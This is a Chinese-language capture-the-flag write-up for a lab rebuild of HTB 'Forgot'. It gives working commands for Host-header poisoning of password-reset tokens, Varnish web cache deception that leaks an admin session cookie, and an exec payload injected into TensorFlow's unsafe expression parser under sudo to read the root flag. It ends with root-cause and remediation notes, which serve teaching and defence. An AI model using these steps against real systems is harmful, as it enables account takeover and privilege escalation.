# HTB Forgot — 完整题解

<!-- TTP-WRITEUP:COMMON:BEGIN -->
## 环境与目标

Forgot 是一台以 Helpdesk 业务为入口的 Linux 靶机。公开入口为 HTTP 服务，后续通过真实 OpenSSH 取得普通用户权限，再利用目标上的 TensorFlow 2.6.3 不安全表达式解析路径完成容器内提权。

本 Lab 使用单个 Linux Docker 目标。目标域名为 forgot.trytopwn.test，部署时应将它解析到当前 Lab 实例的内网地址。对外提供的服务只有 HTTP/80 和 SSH/22；Flask、MySQL 与 Varnish 管理接口不单独暴露。攻击机需要通过 Lab 网络访问目标，也需要在进行密码重置链接测试时提供一个目标可达的私网 HTTP 回调地址。

正常业务包括公开 Helpdesk 页面、登录、密码恢复、用户工单、管理员审阅请求和管理员工单页面。应用中的两个后台访问流程彼此独立：密码重置访问器会访问待处理的重置链接；管理员审阅会话则登录管理账户并访问用户提交的审阅链接。后者经由 Varnish 访问 Flask，而不是绕过缓存直接连接后端。

原始自定义 Flask 应用未找到可完整核实的公开上游源码。本 Lab 根据公开技术资料重建业务页面、路由、数据库记录、后台访问器、Varnish 行为和 ML 审查逻辑；Varnish 6.2.0、MySQL 8.0.31、OpenSSH 和 TensorFlow CPU 2.6.3 使用真实组件与固定版本。重建边界和版本来源记录在 labs/forgot/README.md 与 labs/forgot/SOURCE-LOCK.md。

本题有两个 Flag 阶段：通过 SSH 取得 Diego 用户的 User Flag，以及通过 sudo 授权的 TensorFlow 审查脚本取得容器 root 的 Root Flag。这里的 root 是目标容器内部 UID 0，不代表 Worker 宿主机或其他基础设施主机被攻破。
<!-- TTP-WRITEUP:COMMON:END -->

<!-- TTP-WRITEUP:STAGE:BEGIN user-flag -->
## 第一阶段：从 Helpdesk 取得 SSH 用户权限

### 识别账户恢复入口与用户名线索

先访问 Helpdesk 首页并检查返回的 HTML。页面源码中存在一条迁移账户注释，给出一个有效的普通用户标识：

~~~bash
$ curl -sS -H 'Host: forgot.trytopwn.test' http://<TARGET_IP>/ | grep -i 'Support migration account reference'
<!-- Support migration account reference: robert-dev-10090 -->
~~~

该账户的初始密码未知。正常的密码恢复页面允许用户请求重置链接，因此下一步应检查链接由谁访问，以及重置链接的主机名从哪里取得。

### 利用 Host Header 污染密码重置链接

应用在处理 /forgot 请求时，会使用当前请求的 Host Header 拼接完整的重置 URL，并将 URL 与 token 保存到数据库。后台密码重置访问器随后读取这些记录并访问链接。访问器只接受 HTTP 私网 IP 地址作为外部回调目标，包括 10.0.0.0/8、172.16.0.0/12 和 192.168.0.0/16；因此回调监听器必须绑定攻击机在 Lab VPN 中的私网地址，不能使用公网地址或仅在本机可达的 127.0.0.1。

先在攻击机上确认 VPN 接口地址，并启动 HTTP 监听器。以下地址仅为格式示例，实际使用当前攻击机分配到的 VPN 地址：

~~~bash
$ ip -br addr show tun0
tun0             UP             10.10.14.47/23

$ python3 -m http.server 8000 --bind <ATTACKBOX_VPN_IP>
Serving HTTP on <ATTACKBOX_VPN_IP> port 8000 ...
~~~

在另一个终端中，将请求的 Host Header 改为攻击机的 VPN 地址和监听端口，并请求普通用户的密码重置：

~~~bash
$ curl -i -H 'Host: <ATTACKBOX_VPN_IP>:8000' \
  'http://<TARGET_IP>/forgot?username=robert-dev-10090'
HTTP/1.1 200 OK
...
Password reset link has been sent to user inbox. Please use the link to reset your password
~~~

应用保存的链接会指向攻击机监听器。后台访问器访问该 URL 时，重置 token 会出现在 HTTP 请求路径的查询参数中。Python HTTP Server 即使因为路径不存在而返回 404，也会在访问日志中记录完整请求路径；后台访问器只要求请求成功发出，并不要求回调页面返回特定内容。

~~~text
"GET /reset?token=<CAPTURED_TOKEN> HTTP/1.1" 404 -
~~~

从监听器日志中复制完整的 /reset?token=... 路径。随后将请求 Host Header 改回目标应用域名，并通过应用原生的密码重置表单提交新密码：

~~~bash
$ RESET_PATH='<从回调日志复制的 /reset?token=...>'
$ curl -i -H 'Host: forgot.trytopwn.test' -X POST \
  --data-urlencode 'password=<NEW_PASSWORD>' \
  --data-urlencode 'confirm=<NEW_PASSWORD>' \
  "http://<TARGET_IP>$RESET_PATH"
HTTP/1.1 200 OK
...
Password updated
~~~

这里取得的是应用真正生成的重置 token，并通过正常的 /reset 路由更新账户密码；不需要伪造重置 API，也不需要直接修改数据库。

### 登录用户并提交管理员审阅请求

使用刚设置的新密码登录普通用户账户，并保留会话 Cookie：

~~~bash
$ curl -sS -c cookies.txt -b cookies.txt \
  -H 'Host: forgot.trytopwn.test' \
  --data-urlencode 'username=robert-dev-10090' \
  --data-urlencode 'password=<NEW_PASSWORD>' \
  -L "http://<TARGET_IP>/login" | grep 'Logged In As'
<span class="account">Logged In As robert-dev-10090</span>
~~~

登录后的 Workspace 提供 Request an administrator review 功能。审阅请求包含一个链接，应用会检查该链接的协议、主机名和端口：它必须使用 HTTP、无显式端口，并且主机名必须是当前 Helpdesk 主机或本机回环地址。因此这里使用目标域名本身，并在路径中加入一个唯一的 static 路径段：

~~~bash
$ CACHE_SUFFIX=$(python3 -c 'import uuid; print(uuid.uuid4().hex)')
$ CACHE_URL="http://forgot.trytopwn.test/admin_tickets/static/$CACHE_SUFFIX"

$ curl -sS -b cookies.txt -c cookies.txt \
  -H 'Host: forgot.trytopwn.test' \
  --data-urlencode 'issue=Support portal question' \
  --data-urlencode "link=$CACHE_URL" \
  --data-urlencode 'reason=Please review this support request.' \
  -L "http://<TARGET_IP>/escalate" | grep -i 'queued for administrator review'
Your request has been queued for administrator review.
~~~

等待后台管理员审阅会话访问该 URL 后，再由攻击者首次请求同一个 URL。不要在管理员访问之前先用匿名会话请求它，否则 Varnish 可能会把未登录的重定向响应缓存起来。若发生这种情况，应提交一个新的审阅请求，并使用新的唯一路径后缀。

### 利用 Varnish Web Cache Deception 读取管理员响应

关键差异出现在 Varnish 和 Flask 对 URL 的处理方式上：

- Varnish 的 VCL 将 URL 中包含 /static 的请求纳入缓存，并把后端响应标记为 public。
- Flask 的 /admin_tickets/<path:path> 是一个通配路由。无论后缀是什么，它都会执行同一个管理员工单页面处理逻辑。
- 管理员审阅会话访问 /admin_tickets/static/<suffix> 时，后端返回的是已认证的管理员页面，而不是静态文件。
- Varnish 将该响应和 Set-Cookie 会话头一起缓存；缓存键不按用户 Cookie 隔离，因此匿名请求者可以收到管理员会话响应。

在管理员访问完成后，使用不带普通用户 Cookie 的请求访问刚才的 URL，并保存响应头和返回的管理员页面：

~~~bash
$ curl -sS -D cache.headers -c admin.cookies \
  -H 'Host: forgot.trytopwn.test' \
  "http://<TARGET_IP>/admin_tickets/static/$CACHE_SUFFIX" \
  -o admin.html

$ grep -iE '^(HTTP/|Cache-Control:|Set-Cookie: session=)' cache.headers
HTTP/1.1 200 OK
Cache-Control: public, max-age=240
Set-Cookie: session=<ADMIN_SESSION>; ...

$ grep -E 'Infrastructure access review|diego /' admin.html
...
~~~

响应中的 Set-Cookie 是管理员会话 Cookie。使用该 Cookie 请求正常的管理员工单路由，即可读取管理员审阅内容：

~~~bash
$ curl -sS -b admin.cookies \
  -H 'Host: forgot.trytopwn.test' \
  "http://<TARGET_IP>/admin_tickets" -o admin-tickets.html

$ grep -E 'Infrastructure access review|diego /' admin-tickets.html
...
~~~

管理员工单中包含 Diego 的 SSH 维护账户凭据。这里的漏洞属于 Web Cache Deception：攻击者利用后端路由与缓存规则对同一 URL 的不同理解，使敏感的已认证响应被共享缓存保存。它不是通过修改缓存响应内容实现的传统 Cache Poisoning。

### 使用恢复的凭据登录 SSH 并读取 User Flag

从管理员工单中提取 Diego 的凭据，通过目标的真实 OpenSSH 服务登录：

~~~bash
$ ssh diego@<TARGET_IP>
diego@<TARGET_IP>'s password: <从管理员工单中恢复的口令>

diego@forgot:~$ id
uid=<普通用户 UID>(diego) gid=<普通用户 GID>(diego) groups=...

diego@forgot:~$ cat /home/diego/user.txt
TTP{...}
~~~

至此，攻击链从公开 Helpdesk 入口经过 Host Header 密码重置链接污染、管理员审阅、Varnish 跨用户缓存泄露和凭据复用，最终取得真实 Linux 用户 Diego 的 SSH 会话。
<!-- TTP-WRITEUP:STAGE:END user-flag -->

<!-- TTP-WRITEUP:STAGE:BEGIN root-flag -->
## 第二阶段：利用 TensorFlow 不安全解析器取得 Root Flag

### 确认 Diego 的 sudo 权限边界

在 Diego 的 SSH 会话中检查 sudo 规则：

~~~bash
diego@forgot:~$ sudo -l
User diego may run the following commands on forgot:
    (root) NOPASSWD: /opt/security/ml_security.py
~~~

Diego 不能直接读取 /root/root.txt。sudo 只允许其以 root 身份执行指定的 ML 审查脚本 /opt/security/ml_security.py，不允许任意命令或 Shell。目标文件由 root 拥有，权限为 0600。

~~~bash
diego@forgot:~$ cat /root/root.txt
cat: /root/root.txt: Permission denied
~~~

因此需要检查这个被授权脚本如何处理用户提交的审阅内容。

### 理解 ML 审查流程与危险解析器

用户在 Web 端提交管理员审阅请求时，应用会把 reason 字段写入 escalate 表。ML 审查脚本以 Diego 的 sudo 授权运行，但实际进程身份是 root。它会读取数据库中的所有 reason，执行以下处理：

1. 使用 Doc2Vec 将文本转换为 18 维向量。
2. 计算 8 个与 HTML/XSS 特征有关的计数值，组成 26 维特征向量。
3. 依次运行六个分类器，并按固定权重合成风险分数。
4. 只有分数达到 0.5 的记录才会进入 TensorFlow 表达式解析流程。
5. 对通过分类的输入调用 TensorFlow 2.6.3 的 preprocess_input_exprs_arg_string，并显式传入 safe=False。

问题不在于 ML 分类器本身，而在于分类通过后，未可信的 reason 字符串仍被交给了不安全表达式解析器。受影响的 TensorFlow 2.6.3 实现会在 safe=False 路径中执行 Python 表达式。ML 分类器只是一个输入过滤门槛，不是代码执行沙箱，也不能作为授权边界。

### 构造可通过分类器的表达式并读取 Root Flag

保留第一阶段的普通用户 Web 会话 Cookie，在 AttackBox 上创建以下审阅内容。表达式使用 exec 执行 Python 语句，读取 /root/root.txt，并将进程 UID 和 Flag 内容打印到脚本标准输出。末尾的 # 将 HTML 标记作为 Python 注释处理：解析器不会执行 HTML，但 ML 特征提取仍然能看到 script、http 和 .js 等标记。

~~~bash
$ cat > root-probe.txt <<'PAYLOAD'
hello=exec("print('TTP_ROOT_CONTEXT '+open('/proc/self/status').read().split('Uid:')[1].splitlines()[0]+' TTP_ROOT_FLAG_VALUE '+open('/root/root.txt').read().strip())")#<script src='http://example.test/xss.js'></script>
PAYLOAD
~~~

通过正常的审阅表单提交这段 reason。链接使用普通 Helpdesk 页面即可；ML 审查脚本读取的是数据库中的 reason，不要求审阅链接本身包含漏洞路径：

~~~bash
$ curl -sS -b cookies.txt -c cookies.txt \
  -H 'Host: forgot.trytopwn.test' \
  --data-urlencode 'issue=Support portal question' \
  --data-urlencode 'link=http://forgot.trytopwn.test/help' \
  --data-urlencode "reason=$(cat root-probe.txt)" \
  -L "http://<TARGET_IP>/escalate" | grep -i 'queued for administrator review'
Your request has been queued for administrator review.
~~~

随后回到 Diego 的 SSH 会话，执行唯一获准的 sudo 程序：

~~~bash
diego@forgot:~$ sudo -n /opt/security/ml_security.py
TTP_ROOT_CONTEXT 0 0 0 0 TTP_ROOT_FLAG_VALUE TTP{...}
~~~

输出中的四个 UID 字段均为 0，说明表达式在目标容器的 root 进程上下文中执行；TTP_ROOT_FLAG_VALUE 后面的内容就是 Root Flag。这里没有通过 Docker Socket、容器管理接口或直接文件挂载读取 Flag，实际读取动作发生在被 sudo 授权的 TensorFlow 解析流程中。

### 漏洞根因与修复建议

根因是将用户可控文本交给能够执行 Python 表达式的解析器，并把 safe=False 当成普通解析选项使用。分类器分数不能证明输入安全，也不能阻止表达式解析器访问进程权限范围内的文件。

修复时应将审阅文本始终作为数据处理，避免对用户输入调用 eval、exec 或等价的动态表达式解析功能；确有需要时使用严格的结构化格式和白名单字段。应升级到包含安全修复的 TensorFlow 版本，并在升级后使用相同的表达式执行测试作为负向对照。此外，应重新评估是否必须让 ML 审查程序以 root 身份运行；如果业务只需要读取有限数据，应使用专用低权限账户和最小化文件访问权限。

本 Lab 的独立验收会同时检查受影响的 TensorFlow 2.6.3 执行路径，以及官方 TensorFlow 2.6.4 CLI 源码的修补行为。后者必须拒绝同类可执行表达式。最终 Root 权限仅限目标容器，不涉及 Worker 宿主机。
<!-- TTP-WRITEUP:STAGE:END root-flag -->
